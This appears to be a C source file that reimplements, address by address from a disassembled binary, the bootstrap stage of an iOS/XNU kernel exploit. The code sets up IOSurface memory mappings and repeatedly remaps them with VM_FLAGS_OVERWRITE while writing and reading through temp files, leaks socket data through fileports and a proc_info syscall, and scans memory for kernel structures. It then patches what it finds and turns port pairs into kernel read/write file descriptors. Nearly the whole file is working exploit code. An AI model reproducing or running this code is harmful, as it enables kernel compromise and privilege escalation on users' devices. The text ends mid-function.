//
//  ax_physrw_bootstrap.c
//  M011 step 0 — physrw bootstrap chain, portable logic.
//
//  Stage by stage, against the original instruction stream:
//
//  0x10050fa50  temp files
//      confstr(_CS_DARWIN_USER_TEMP_DIR=0x10001, buf, 0x400)  x2
//      arc4random -> "/%08x" -> strcat into each dir buffer
//      0x10051070c(path): fopen(path, "w") + setvbuf (0x1005107d0/0x100510818),
//      so the file exists before open(O_RDWR) runs
//      open(path, O_RDWR=2) -> [0x101062354] (first), [0x101062350] (second)
//      remove(path) x2, fcntl(fd, F_NOCACHE=0x30, 1) x2
//
//  0x100510ad8  surface A
//      [0x101062658] = 1
//      CFDictionary{IOSurfaceAllocSize=0x8000, IOSurfaceMemoryRegion="PurpleGfxMem"}
//      IOSurfaceCreate -> IOSurfaceGetBaseAddress
//      mach_make_memory_entry_64(size=0x8000, offset=base, prot=3, &object)
//      mach_vm_map(&addr, 0x8000, 0, flags=9, object, 0, 0, 3, 3, 2)
//      [0x10106265c] = object, [0x101062660] = addr
//
//  0x10051135c  surface B
//      CFDictionary{IOSurfaceAllocSize=size, IOSurfaceAddress=address}
//      IOSurfaceCreate -> IOSurfacePrefetchPages -> append {size, ref}
//      (0x101062668 is the count, guarded by idx < 0x1000)
//
//  0x1005117d4  OVERWRITE verify
//      [0x101062370] = fd, [0x101062378] = arg
//      pattern -> verify_buf[0] and -> map_base + 0x4000
//      pwritev(fd, {map_base + 0x3f00, 0x1000}, 1, 0x3f00)
//      mach_vm_map(&map_base, map_overwrite ? 0x8000 : 0, 0, 0x4000,
//                  mem_object, 0, 0, 3, 3, 2)
//      loop: pread(fd, buf, 0xf00, 0x4000); match *(u64*)buf == pattern
//            -> [0x101072680] = iter, [0x101062370] = 0, return
//            else usleep(1), iter++, while (iter < [0x101072680] + 0x64)
//
//  0x100511b20  leak
//      socket(30, 2, 0x3a); fileport_makeport(fd, &port); close(fd)
//      bzero(buf, 0x400); syscall(0x150, 6, getpid(), 3, port, buf, 0x400)
//      ptr = *(u64*)(buf + 0x110); ports[idx] = port; ptrs[idx] = ptr
//      (the caller at 0x10050cb7c does idx++, this module does it in place)
//
#include "ax_physrw_bootstrap.h"

#include <string.h>

/* ------------------------------------------------------------------ */
/* Portable helpers (no stdio, no POSIX)                               */
/* ------------------------------------------------------------------ */

static size_t ax_strnlen(const char *s, size_t max)
{
    size_t n = 0;
    if (!s) {
        return 0;
    }
    while (n < max && s[n] != '\0') {
        n++;
    }
    return n;
}

/* memcpy-based so unaligned addresses and strict aliasing are both fine. */
static uint64_t ax_load64(const void *p)
{
    uint64_t v = 0;
    memcpy(&v, p, sizeof(v));
    return v;
}

static void ax_store64(void *p, uint64_t v)
{
    memcpy(p, &v, sizeof(v));
}

/* "/%08x" with arc4random's u32, written without stdio. */
static void ax_format_temp_suffix(char out[10], uint32_t value)
{
    static const char hex[] = "0123456789abcdef";
    out[0] = '/';
    out[1] = hex[(value >> 28) & 0xfu];
    out[2] = hex[(value >> 24) & 0xfu];
    out[3] = hex[(value >> 20) & 0xfu];
    out[4] = hex[(value >> 16) & 0xfu];
    out[5] = hex[(value >> 12) & 0xfu];
    out[6] = hex[(value >> 8) & 0xfu];
    out[7] = hex[(value >> 4) & 0xfu];
    out[8] = hex[value & 0xfu];
    out[9] = '\0';
}

/* ------------------------------------------------------------------ */
/* init / release                                                      */
/* ------------------------------------------------------------------ */

void ax_physrw_bootstrap_init(ax_physrw_bootstrap_t *st,
                              const ax_physrw_host_ops_t *ops)
{
    if (!st) {
        return;
    }
    memset(st, 0, sizeof(*st));
    if (ops) {
        st->ops = *ops;
    }
    st->temp_fd[0] = -1;
    st->temp_fd[1] = -1;
    /* 0x1010d8f48 / 0x1010d8f4c are BSS (0) upstream until the window scan
     * derives them; -1 is the reimplementation-side "not derived" sentinel so
     * an early read cannot be mistaken for fd 0. */
    st->kread_fd = -1;
    st->kwrite_fd = -1;
    st->verify_extra = AX_PHYSRW_VERIFY_EXTRA_ATTEMPTS;
    st->verify_log_at = AX_PHYSRW_VERIFY_LOG_AT;
    st->verify_max_attempts = 0;
    st->last_syscall_ret = 0;
    st->last_pread_ret = 0;

    /* 0x1010622f0 is built from two arc4random draws in the original. */
    if (st->ops.arc4random) {
        uint64_t lo = (uint64_t)st->ops.arc4random();
        uint64_t hi = (uint64_t)st->ops.arc4random();
        st->verify_pattern = ((hi & 0xffffffffull) << 32) | (lo & 0xffffffffull);
    }
    if (st->verify_pattern == 0) {
        /* A zero canary would match a zeroed read-back buffer. */
        st->verify_pattern = 0x4158504841534552ull; /* "AXPHASER" */
    }
}

void ax_physrw_release_ports(ax_physrw_bootstrap_t *st)
{
    if (!st) {
        return;
    }

    /* 0x1005127e8: for (i = 0; i < [0x101062650]; i++)
     *     mach_port_deallocate(mach_task_self(), ports[i]);
     * [0x101062650] = 0; */
    for (uint32_t i = 0; i < st->handle_index && i < AX_PHYSRW_MAX_HANDLES; i++) {
        if (st->ports[i] != 0 && st->ops.mach_port_deallocate != NULL) {
            st->ops.mach_port_deallocate(st->ports[i]);
        }
        st->ports[i] = 0;
        st->ptrs[i] = 0;
    }
    st->handle_index = 0;
}

void ax_physrw_bootstrap_release(ax_physrw_bootstrap_t *st)
{
    if (!st) {
        return;
    }

    for (uint32_t i = 0; i < st->surface_count && i < AX_PHYSRW_MAX_SURFACES; i++) {
        if (st->surfaces[i].ref && st->ops.surface_release != NULL) {
            st->ops.surface_release(st->surfaces[i].ref);
        }
        st->surfaces[i].ref = NULL;
        st->surfaces[i].size = 0;
    }
    st->surface_count = 0;

    ax_physrw_release_ports(st);

    for (int i = 0; i < 2; i++) {
        if (st->temp_fd[i] >= 0 && st->ops.close_fd != NULL) {
            st->ops.close_fd(st->temp_fd[i]);
        }
        st->temp_fd[i] = -1;
    }

    st->inflight_fd = 0;
    st->inflight_arg = 0;
}

/* ------------------------------------------------------------------ */
/* 0x10050fa50 — two unlinked temp files                               */
/* ------------------------------------------------------------------ */

ax_physrw_status_t ax_physrw_temp_files(ax_physrw_bootstrap_t *st)
{
    char path[2][AX_PHYSRW_TEMP_PATH_MAX];
    char suffix[10];

    if (!st || st->ops.confstr == NULL ||
        st->ops.arc4random == NULL ||
        st->ops.create_file == NULL ||
        st->ops.open_rdwr == NULL ||
        st->ops.remove_file == NULL ||
        st->ops.fcntl_set == NULL ||
        st->ops.close_fd == NULL) {
        return AX_PHYSRW_ERR_ARG;
    }

    for (int i = 0; i < 2; i++) {
        memset(path[i], 0, sizeof(path[i]));
        if (st->ops.confstr(AX_PHYSRW_CS_DARWIN_USER_TEMP_DIR, path[i],
                            sizeof(path[i])) <= 0) {
            return AX_PHYSRW_ERR_TEMP_PATH;
        }

        ax_format_temp_suffix(suffix, st->ops.arc4random());

        size_t used = ax_strnlen(path[i], sizeof(path[i]));
        size_t add = ax_strnlen(suffix, sizeof(suffix));
        /* __strcat_chk(dir, suffix, 0x400) */
        if (used + add + 1 > sizeof(path[i])) {
            return AX_PHYSRW_ERR_TEMP_PATH;
        }
        memcpy(path[i] + used, suffix, add + 1);
    }

    /* 0x10051070c(path) x2 — without the create, open(O_RDWR) is ENOENT. */
    if (st->ops.create_file(path[0]) != 0) {
        return AX_PHYSRW_ERR_TEMP_CREATE;
    }
    if (st->ops.create_file(path[1]) != 0) {
        return AX_PHYSRW_ERR_TEMP_CREATE;
    }

    int fd0 = st->ops.open_rdwr(path[0], AX_PHYSRW_O_RDWR);
    if (fd0 < 0) {
        return AX_PHYSRW_ERR_TEMP_OPEN;
    }
    int fd1 = st->ops.open_rdwr(path[1], AX_PHYSRW_O_RDWR);
    if (fd1 < 0) {
        st->ops.close_fd(fd0);
        return AX_PHYSRW_ERR_TEMP_OPEN;
    }

    st->ops.remove_file(path[0]);
    st->ops.remove_file(path[1]);
    st->ops.fcntl_set(fd0, AX_PHYSRW_F_NOCACHE, 1);
    st->ops.fcntl_set(fd1, AX_PHYSRW_F_NOCACHE, 1);

    st->temp_fd[0] = fd0; /* 0x101062354 */
    st->temp_fd[1] = fd1; /* 0x101062350 */
    return AX_PHYSRW_OK;
}

/* ------------------------------------------------------------------ */
/* 0x100510ad8 — 0x8000 surface + memory entry + map anywhere          */
/* ------------------------------------------------------------------ */

ax_physrw_status_t ax_physrw_surface_a(ax_physrw_bootstrap_t *st)
{
    if (!st || st->ops.surface_create == NULL ||
        st->ops.surface_base_address == NULL ||
        st->ops.surface_release == NULL ||
        st->ops.mach_make_memory_entry_64 == NULL ||
        st->ops.mach_vm_map == NULL) {
        return AX_PHYSRW_ERR_ARG;
    }

    void *surface = st->ops.surface_create(AX_PHYSRW_SURFACE_A_SIZE, 0,
                                           "PurpleGfxMem");
    if (!surface) {
        return AX_PHYSRW_ERR_SURFACE;
    }

    /* 0x100511074: [0x101062658] = 1, the remap later asks for 0x8000. */
    st->map_overwrite = true;

    uint64_t base = st->ops.surface_base_address(surface);
    if (base == 0) {
        st->ops.surface_release(surface);
        return AX_PHYSRW_ERR_SURFACE;
    }

    uint64_t size = AX_PHYSRW_SURFACE_A_SIZE;
    uint32_t object = 0;
    int kr = st->ops.mach_make_memory_entry_64(&size, base, 3 /*RW*/, &object);
    if (kr != 0) {
        st->ops.surface_release(surface);
        return AX_PHYSRW_ERR_MEM_ENTRY;
    }

    uint64_t addr = 0;
    kr = st->ops.mach_vm_map(&addr, size, 0, (uint32_t)AX_PHYSRW_VM_FLAGS_ANYWHERE,
                             object, 0, false, 3, 3, 2 /*VM_INHERIT_NONE*/);
    if (kr != 0) {
        st->ops.surface_release(surface);
        return AX_PHYSRW_ERR_MAP;
    }

    /* 0x100511300 / 0x100511324: the surface ref is dropped, the memory
     * entry keeps the pages alive; the object and the base are cached. */
    st->mem_object = object;
    st->map_base = addr;
    st->ops.surface_release(surface);

    /* 0x100511188 / 0x1005111ec plant the canary at map_base + 0 and + 8.
     * The original does it before the map, which is only safe once
     * 0x101062660 is populated; doing it after is equivalent and never
     * dereferences a null base. */
    if (st->map_base != 0) {
        ax_store64((void *)(uintptr_t)(st->map_base + 0), st->verify_pattern);
        ax_store64((void *)(uintptr_t)(st->map_base + 8), st->verify_pattern);
    }

    return AX_PHYSRW_OK;
}

/* ------------------------------------------------------------------ */
/* 0x10051135c — IOSurface at (size, address) + prefetch               */
/* ------------------------------------------------------------------ */

ax_physrw_status_t ax_physrw_surface_b(ax_physrw_bootstrap_t *st, uint64_t size,
                                       uint64_t address)
{
    if (!st || st->ops.surface_create == NULL ||
        st->ops.surface_release == NULL) {
        return AX_PHYSRW_ERR_ARG;
    }
    if (st->surface_count >= AX_PHYSRW_MAX_SURFACES) {
        return AX_PHYSRW_ERR_SURFACES_FULL;
    }

    void *surface = st->ops.surface_create(size, address, NULL);
    if (!surface) {
        return AX_PHYSRW_ERR_SURFACE;
    }

    if (st->ops.surface_prefetch != NULL) {
        st->ops.surface_prefetch(surface);
    }

    /* 0x1005117ac: stp x19, x20, [array + idx * 16]; count++ */
    st->surfaces[st->surface_count].size = size;
    st->surfaces[st->surface_count].ref = surface;
    st->surface_count++;
    return AX_PHYSRW_OK;
}

/* ------------------------------------------------------------------ */
/* 0x1005117d4 — OVERWRITE remap + read-back verify                    */
/* ------------------------------------------------------------------ */

ax_physrw_status_t ax_physrw_verify_map(ax_physrw_bootstrap_t *st)
{
    if (!st || st->ops.pwritev_one == NULL ||
        st->ops.pread == NULL ||
        st->ops.mach_vm_map == NULL) {
        return AX_PHYSRW_ERR_ARG;
    }
    if (st->temp_fd[0] < 0) {
        return AX_PHYSRW_ERR_TEMP_OPEN;
    }
    if (st->map_base == 0) {
        return AX_PHYSRW_ERR_MAP;
    }

    /* 0x10051181c / 0x100511828 publish the in-flight fd and argument. */
    st->inflight_fd = (uint64_t)(uint32_t)st->temp_fd[0];

    /* 0x100511850: pattern into the read-back buffer.
     * 0x100511858: pattern into map_base + 0x4000, i.e. page offset 0x100 of
     * the 0x1000 bytes pwritev is about to push into the file object. */
    ax_store64(st->verify_buf, st->verify_pattern);
    ax_store64((void *)(uintptr_t)(st->map_base + AX_PHYSRW_VERIFY_READ_OFFSET),
               st->verify_pattern);

    int64_t wrote = st->ops.pwritev_one(st->temp_fd[0],
        (const void *)(uintptr_t)(st->map_base + AX_PHYSRW_VERIFY_WRITE_OFFSET),
        AX_PHYSRW_VERIFY_WRITE_LENGTH, AX_PHYSRW_VERIFY_WRITE_OFFSET);
    if (wrote < 0) {
        return AX_PHYSRW_ERR_PWRITEV;
    }

    /* 0x100511990: the address slot handed to mach_vm_map is seeded with
     * [0x101062660] (map_base), not zero — VM_FLAGS_OVERWRITE remaps there. */
    uint64_t addr = st->map_base;
    uint64_t size = st->map_overwrite ? AX_PHYSRW_VERIFY_MAP_SIZE : 0;
    int kr = st->ops.mach_vm_map(&addr, size, 0,
                                 (uint32_t)AX_PHYSRW_VM_FLAGS_OVERWRITE,
                                 st->mem_object, 0, false, 3, 3, 2);
    if (kr != 0) {
        return AX_PHYSRW_ERR_MAP;
    }
    st->map_base = addr;

    /* 0x100511aa4: bound = [0x101072680] + 0x64, re-read every pass. */
    uint64_t bound = st->verify_iterations + (uint64_t)st->verify_extra;
    if ((uint64_t)st->verify_max_attempts > bound) {
        bound = (uint64_t)st->verify_max_attempts;
    }

    uint64_t iter = 0;
    for (;;) {
        if (iter == (uint64_t)st->verify_log_at) {
            st->verify_log_hits++; /* 0x100511a20 diagnostic */
        }

        int64_t got = st->ops.pread(st->temp_fd[0], st->verify_buf,
                                    AX_PHYSRW_VERIFY_READ_LENGTH,
                                    AX_PHYSRW_VERIFY_READ_OFFSET);
        st->last_pread_ret = got;

        /* Deviation D1: the original compares the buffer unconditionally and
         * ignores pread's result, so a failed pread would look like a match
         * (the canary is pre-seeded). Requiring the read to cover the canary
         * removes that false positive without changing the retry path. */
        bool match = (got >= 8) &&
                     (ax_load64(st->verify_buf) == st->verify_pattern);
        if (match) {
            st->verify_iterations = iter; /* 0x100511af4 */
            st->inflight_fd = 0;          /* 0x100511afc */
            st->inflight_arg = 0;
            return AX_PHYSRW_OK;
        }

        if (st->ops.usleep != NULL) {
            st->ops.usleep(1);
        }
        if (iter == (uint64_t)st->verify_log_at) {
            st->verify_log_hits++; /* 0x100511a80 diagnostic */
        }

        iter++;
        if (iter < bound) {
            continue;
        }
        return AX_PHYSRW_ERR_VERIFY;
    }
}

/* ------------------------------------------------------------------ */
/* 0x100511b20 — fileport + proc_info(336): socket_info, +0x110 is      */
/*               inpcb->inp_gencnt (a counter, not a kernel pointer)    */
/* ------------------------------------------------------------------ */

ax_physrw_status_t ax_physrw_leak(ax_physrw_bootstrap_t *st)
{
    if (!st || st->ops.socket == NULL ||
        st->ops.fileport_makeport == NULL ||
        st->ops.close_fd == NULL ||
        st->ops.syscall6 == NULL ||
        st->ops.getpid == NULL) {
        return AX_PHYSRW_ERR_ARG;
    }
    if (st->handle_index >= AX_PHYSRW_MAX_HANDLES) {
        return AX_PHYSRW_ERR_HANDLES_FULL;
    }

    int fd = st->ops.socket(AX_PHYSRW_SOCKET_DOMAIN, AX_PHYSRW_SOCKET_TYPE,
                            AX_PHYSRW_SOCKET_PROTOCOL);
    if (fd < 0) {
        return AX_PHYSRW_ERR_SOCKET;
    }

    uint32_t port = 0;
    int rc = st->ops.fileport_makeport(fd, &port);
    st->ops.close_fd(fd); /* the original closes before checking the result */
    if (rc != 0) {
        return AX_PHYSRW_ERR_FILEPORT;
    }

    memset(st->proc_info_buf, 0, sizeof(st->proc_info_buf));
    int64_t ret = st->ops.syscall6(AX_PHYSRW_SYSCALL_PROC_INFO,
                                   AX_PHYSRW_PROC_INFO_CALL,
                                   (int64_t)st->ops.getpid(),
                                   AX_PHYSRW_PROC_INFO_FLAVOR,
                                   (int64_t)(uint32_t)port,
                                   (int64_t)(uintptr_t)st->proc_info_buf,
                                   (int64_t)AX_PHYSRW_PROC_INFO_SIZE);
    /* The original discards this; we keep it for diagnostics only. */
    st->last_syscall_ret = ret;

    uint64_t ptr = ax_load64(st->proc_info_buf + AX_PHYSRW_PROC_INFO_PTR_OFFSET);
    st->ports[st->handle_index] = port;
    st->ptrs[st->handle_index] = ptr;
    st->handle_index++; /* caller-side increment at 0x10050cb7c */
    return AX_PHYSRW_OK;
}

/* ------------------------------------------------------------------ */
/* 0x101062440 — identity key table (8 x 0x40)                         */
/* ------------------------------------------------------------------ */

/* 0x100510918 — one insertion attempt.  The original is a chain of
 * PAC-signed two-way tables (0x100eaf970 .. 0x100eaf9d0); every "reject"
 * arm lands on 0x100510ac0, which is just the epilogue, so a rejected key
 * is a silent return and never an abort.
 *
 *   0x100510940  cmp x0,#0 / cset eq      -> NULL            -> return
 *   0x1005109b8  ldrb w8,[x0] / cmp #0    -> *key == 0       -> return
 *   0x1005109dc  strnlen(key, 0x3f)       -> len == 0        -> return
 *   0x100510a34  memcmp(table+i*0x40,key,0x40) == 0          -> return
 *   0x100510a80  cmp count,#7 / cset hi   -> count > 7       -> return
 *   0x100510a9c  memset(slot,0,0x40) + memcpy(slot,key,len) + count++
 *
 * Note: there is NO length ceiling inside 0x100510918.  The `cmp x0,#0xf`
 * lives in the wrapper (0x1005108a0) and only selects whether the 15-byte
 * prefix copy is registered; len is capped by strnlen(key, 0x3f) = 63, which
 * still fits the 0x40-byte slot.
 *
 * Returns true when the key is present afterwards (inserted or duplicate). */
static bool ax_key_insert(ax_physrw_bootstrap_t *st, const char *key)
{
    if (!st || !key) {
        return false;                       /* 0x100510940: x0 == 0 */
    }
    if (key[0] == '\0') {
        return false;                       /* 0x1005109b8: *key == 0 */
    }

    size_t len = ax_strnlen(key, AX_PHYSRW_KEY_CAPACITY - 1); /* 0x3f */
    if (len == 0) {
        return false;                       /* 0x1005109e4: len == 0 */
    }

    /* Deviation D2: the original memcmp's 0x40 bytes straight out of the
     * caller's buffer, which reads past a short string literal. Comparing up
     * to the NUL gives the same answer for every well-formed slot. */
    for (uint32_t i = 0; i < st->key_count && i < AX_PHYSRW_KEY_SLOTS; i++) {
        if (strncmp(st->keys[i], key, AX_PHYSRW_KEY_CAPACITY) == 0) {
            return true;                    /* duplicate: silent no-op */
        }
    }

    if (st->key_count > AX_PHYSRW_KEY_SLOTS - 1u) {
        return false;                       /* 0x100510a80: cmp count,#7; cset hi */
    }

    memset(st->keys[st->key_count], 0, AX_PHYSRW_KEY_CAPACITY); /* stp q0,q0 x2 */
    memcpy(st->keys[st->key_count], key, len);
    st->key_count++;                        /* 0x100510abc */
    return true;
}

/* 0x100510850 — wrapper.  Exact instruction mapping:
 *
 *   0x100510884  bl 0x100510918            ; insert(key), x0 ignored
 *   0x10051089c  strnlen(key, 0x3f)
 *   0x1005108a0  cmp x0,#0xf / cset hi
 *   0x1005108ac  ldr x9,[0x100eaf960 + 8*hi]
 *   0x1005108cc  braa x9                  ; hi=0 -> 0x1005108ec (epilogue)
 *                                         ; hi=1 -> 0x1005108d0 (prefix copy)
 *   0x1005108d4  ldr  x8,[x19]     / str  x8,[sp,#0x28]   ; key[0..8)
 *   0x1005108dc  ldur x8,[x19,#7]  / stur x8,[sp,#0x2f]   ; key[7..15)
 *   0x1005108d0  strb wzr,[sp,#0x37]                      ; NUL at 15
 *   0x1005108e8  bl 0x100510918            ; insert(15-byte prefix)
 *
 * So a key of 1..15 bytes occupies exactly one slot; a key longer than 15
 * bytes occupies two (the strnlen-capped full key plus its 15-byte prefix).
 * This is the branch the previous revision had inverted. */
ax_physrw_status_t ax_physrw_key_register(ax_physrw_bootstrap_t *st,
                                          const char *key)
{
    if (!st || !key) {
        return AX_PHYSRW_ERR_KEY_INVALID;
    }

    /* 0x100510884: the result is not consumed upstream. */
    bool stored = ax_key_insert(st, key);

    size_t len = ax_strnlen(key, AX_PHYSRW_KEY_CAPACITY - 1); /* 0x3f */
    if (len > AX_PHYSRW_KEY_MAX_LENGTH) {                    /* 0x1005108a0 */
        char truncated[AX_PHYSRW_KEY_CAPACITY];
        memset(truncated, 0, sizeof(truncated));
        memcpy(truncated, key, AX_PHYSRW_KEY_MAX_LENGTH);    /* 0x1005108d4 */
        truncated[AX_PHYSRW_KEY_MAX_LENGTH] = '\0';          /* 0x1005108d0 */
        if (ax_key_insert(st, truncated)) {                  /* 0x1005108e8 */
            stored = true;
        }
    }
    if (stored) {
        return AX_PHYSRW_OK;
    }

    /* Nothing landed: malformed key, or the table was already full. */
    return (st->key_count >= AX_PHYSRW_KEY_SLOTS) ? AX_PHYSRW_ERR_KEYS_FULL
                                                  : AX_PHYSRW_ERR_KEY_INVALID;
}

/* ------------------------------------------------------------------ */
/* 0x100511c30 — window scan                                           */
/* ------------------------------------------------------------------ */

static const uint8_t *ax_memmem(const uint8_t *hay, size_t hay_len,
                                const uint8_t *needle, size_t needle_len)
{
    if (needle_len == 0 || hay_len < needle_len) {
        return NULL;
    }
    for (size_t i = 0; i + needle_len <= hay_len; i++) {
        if (hay[i] == needle[0] &&
            memcmp(hay + i, needle, needle_len) == 0) {
            return hay + i;
        }
    }
    return NULL;
}

/* 0x1005117d4 with an explicit fd/arg/buffer, which is how the scan calls it
 * (0x100511ef8 / 0x100511f50 pass the window as the read-back buffer). */
static ax_physrw_status_t ax_scan_verify(ax_physrw_bootstrap_t *st, int fd,
                                         uint64_t off, uint8_t *buf)
{
    if (!st || !buf || fd < 0) {
        return AX_PHYSRW_ERR_ARG;
    }
    if (st->ops.pwritev_one == NULL || st->ops.pread == NULL ||
        st->ops.mach_vm_map == NULL) {
        return AX_PHYSRW_ERR_ARG;
    }
    if (st->map_base == 0) {
        return AX_PHYSRW_ERR_MAP;
    }

    st->inflight_fd = (uint64_t)(uint32_t)fd;   /* 0x10051181c */
    st->inflight_arg = off;                     /* 0x100511828 */

    ax_store64(buf, st->verify_pattern);        /* 0x100511850 */
    ax_store64((void *)(uintptr_t)(st->map_base + AX_PHYSRW_VERIFY_READ_OFFSET),
               st->verify_pattern);             /* 0x100511858 */

    int64_t wrote = st->ops.pwritev_one(fd,
        (const void *)(uintptr_t)(st->map_base + AX_PHYSRW_VERIFY_WRITE_OFFSET),
        AX_PHYSRW_VERIFY_WRITE_LENGTH, AX_PHYSRW_VERIFY_WRITE_OFFSET);
    if (wrote < 0) {
        return AX_PHYSRW_ERR_PWRITEV;
    }

    uint64_t addr = st->map_base;
    uint64_t size = st->map_overwrite ? AX_PHYSRW_VERIFY_MAP_SIZE : 0;
    int kr = st->ops.mach_vm_map(&addr, size, 0,
                                 (uint32_t)AX_PHYSRW_VM_FLAGS_OVERWRITE,
                                 st->mem_object, 0, false, 3, 3, 2);
    if (kr != 0) {
        return AX_PHYSRW_ERR_MAP;
    }
    st->map_base = addr;

    uint64_t bound = st->verify_iterations + (uint64_t)st->verify_extra;
    if ((uint64_t)st->verify_max_attempts > bound) {
        bound = (uint64_t)st->verify_max_attempts;
    }
    if (bound == 0) {
        bound = 1;
    }

    for (uint64_t iter = 0; iter < bound; iter++) {
        int64_t got = st->ops.pread(fd, buf, AX_PHYSRW_VERIFY_READ_LENGTH,
                                    AX_PHYSRW_VERIFY_READ_OFFSET);
        st->last_pread_ret = got;
        if (got >= 8 && ax_load64(buf) == st->verify_pattern) {
            st->verify_iterations = iter;
            st->inflight_fd = 0;
            st->inflight_arg = 0;
            return AX_PHYSRW_OK;
        }
        if (st->ops.usleep != NULL) {
            st->ops.usleep(1);
        }
    }
    return AX_PHYSRW_ERR_VERIFY;
}

/* 0x100511ffc — heartbeat. Called once per cursor position; the original
 * throttles by comparing the scaled progress against 0x1010d2a88. */
static void ax_scan_progress(ax_physrw_bootstrap_t *st, size_t cursor)
{
    double p = ((double)(cursor >> 10) / AX_PHYSRW_PROGRESS_DIVISOR) *
                   AX_PHYSRW_PROGRESS_SLOPE +
               AX_PHYSRW_PROGRESS_FLOOR;
    if (p < 0.0) {
        p = 0.0;
    }
    if (p > AX_PHYSRW_PROGRESS_CEIL) {
        p = AX_PHYSRW_PROGRESS_CEIL;
    }

    uint32_t ms = (uint32_t)(p * AX_PHYSRW_PROGRESS_SCALE);
    if (ms <= st->scan_progress_ms) {
        return;
    }
    st->scan_progress = p;
    st->scan_progress_ms = ms;
    if (st->ops.progress != NULL) {
        st->ops.progress(p);
    }
}

ax_physrw_status_t ax_physrw_scan_window(ax_physrw_bootstrap_t *st, int fd,
                                         uint64_t off, uint8_t *window,
                                         uint8_t *scratch)
{
    if (!st || !window || !scratch) {
        return AX_PHYSRW_ERR_ARG;
    }
    if (st->ops.fileport_makefd == NULL || st->ops.getsockopt_int == NULL) {
        return AX_PHYSRW_ERR_ARG;
    }
    if (st->handle_index < 2) {
        return AX_PHYSRW_ERR_SCAN;   /* the pair needs ports[i] and ports[i+1] */
    }

    /* Stage 1 — refresh the window, retrying like 0x100511f20. */
    ax_physrw_status_t rc = ax_scan_verify(st, fd, off, window);
    for (uint32_t retry = 0;
         rc != AX_PHYSRW_OK && retry < AX_PHYSRW_SCAN_RETRIES; retry++) {
        rc = ax_scan_verify(st, fd, off, window);
    }
    if (rc != AX_PHYSRW_OK) {
        return rc;
    }

    if (st->key_count == 0) {
        return AX_PHYSRW_ERR_KEY_INVALID;
    }

    size_t cursor = 0;
    while (cursor < AX_PHYSRW_SCAN_SPAN) {
        ax_scan_progress(st, cursor);

        /* Stage 2 — earliest hit across every key, from the shared cursor. */
        const uint8_t *best = NULL;
        for (uint32_t k = 0; k < st->key_count && k < AX_PHYSRW_KEY_SLOTS; k++) {
            size_t klen = ax_strnlen(st->keys[k], AX_PHYSRW_KEY_CAPACITY);
            if (klen == 0) {
                continue;
            }
            const uint8_t *hit = ax_memmem(window + cursor,
                                           AX_PHYSRW_SCAN_SPAN - cursor,
                                           (const uint8_t *)st->keys[k], klen);
            if (hit != NULL && (best == NULL || hit < best)) {
                best = hit;
            }
        }
        if (best == NULL) {
            break;
        }

        size_t pos = (size_t)(best - window);
        size_t next = pos + 1;   /* 0x1005122f4: add x28, x8, #1 */

        /* Stage 3 — the 6-byte 0xFF sentinel in front of the hit. */
        if (pos < 8 || ax_load64(best - 8) != AX_PHYSRW_SCAN_SENTINEL) {
            cursor = next;
            continue;
        }

        /* Stage 4 — pair the hit with one of the leaked inp_gencnt values. */
        if (pos + AX_PHYSRW_SCAN_PAIR_OFFSET + 8 > AX_PHYSRW_SCAN_SPAN) {
            cursor = next;
            continue;
        }
        uint64_t field = ax_load64(best + AX_PHYSRW_SCAN_PAIR_OFFSET);
        int idx = -1;
        for (uint32_t i = 0; i < st->handle_index; i++) {
            if (st->ptrs[i] == field) {
                idx = (int)i;
                break;
            }
        }
        if (idx < 0 || (uint32_t)(idx + 1) >= st->handle_index) {
            cursor = next;
            continue;
        }

        /* Stage 5 — kread base: *(entry + off_a + 8) - off_a. */
        uint32_t off_a = st->struct_off_a ? st->struct_off_a
                                          : AX_PHYSRW_OFF_STRUCT_A;
        uint32_t off_b = st->struct_off_b ? st->struct_off_b
                                          : AX_PHYSRW_OFF_STRUCT_B;
        if (pos + off_a + 16 > AX_PHYSRW_SCAN_SPAN) {
            cursor = next;
            continue;
        }
        uint64_t raw = ax_load64(best + off_a + 8);
        if (raw <= off_a) {
            cursor = next;
            continue;
        }
        st->kread_base = raw - off_a;          /* 0x100512438 */

        /* Stage 6 — hit log (upstream never reads it back). */
        if (st->scan_hits < AX_PHYSRW_SCAN_HIT_LOG) {
            st->scan_hit_values[st->scan_hits] = field;
        }
        st->scan_hits++;                       /* 0x100512410 */

        /* Stage 7 — write-back proof: memcpy(window -> scratch), patch the
         * scratch copy, pwrite it through the file object, then preadv into
         * the mapping and remap 0x14 times (0x100512444 .. 0x1005125bc). */
        if (st->ops.pwrite != NULL && st->ops.preadv_one != NULL &&
            pos + off_b + 16 <= AX_PHYSRW_SCAN_SPAN) {
            memcpy(scratch, window, AX_PHYSRW_SCAN_SPAN);
            ax_store64(scratch + pos + off_b, st->kread_base + off_b);
            ax_store64(scratch + pos + off_b + 8, 0);   /* stp {x10, xzr} */

            st->inflight_fd = (uint64_t)(uint32_t)fd;
            st->inflight_arg = off;
            (void)st->ops.pwrite(fd, scratch, AX_PHYSRW_SCAN_SPAN,
                                 AX_PHYSRW_VERIFY_READ_OFFSET);
            for (uint32_t w = 0; w < AX_PHYSRW_SCAN_WRITEBACK; w++) {
                (void)st->ops.preadv_one(fd,
                                         (void *)(uintptr_t)(st->map_base +
                                                             AX_PHYSRW_VERIFY_WRITE_OFFSET),
                                         AX_PHYSRW_VERIFY_WRITE_LENGTH,
                                         AX_PHYSRW_VERIFY_WRITE_OFFSET);
                uint64_t addr = st->map_base;
                uint64_t size = st->map_overwrite ? AX_PHYSRW_VERIFY_MAP_SIZE : 0;
                if (st->ops.mach_vm_map(&addr, size, 0,
                                        (uint32_t)AX_PHYSRW_VM_FLAGS_OVERWRITE,
                                        st->mem_object, 0, false, 3, 3, 2) == 0) {
                    st->map_base = addr;
                }
            }
        }

        /* Stage 8 — port pair -> kread/kwrite fds. */
        int rfd = st->ops.fileport_makefd(st->ports[idx]);
        if (rfd < 0) {
            return AX_PHYSRW_ERR_SOCKOPT;
        }
        uint64_t probe = 0;
        uint32_t plen = AX_PHYSRW_SO_OPTLEN;
        int gr = st->ops.getsockopt_int(rfd, AX_PHYSRW_SO_LEVEL,
                                        AX_PHYSRW_SO_OPTNAME, &probe, &plen);
        if (gr != 0 || probe == ~0ull) {   /* 0x10051279c: cmn x8,#1 */
            return AX_PHYSRW_ERR_SOCKOPT;
        }
        int wfd = st->ops.fileport_makefd(st->ports[idx + 1]);
        if (wfd < 0) {
            return AX_PHYSRW_ERR_SOCKOPT;
        }
        st->kread_fd = rfd;                /* 0x1010d8f48 */
        st->kwrite_fd = wfd;               /* 0x1010d8f4c */
        return AX_PHYSRW_OK;
    }

    return AX_PHYSRW_ERR_SCAN;
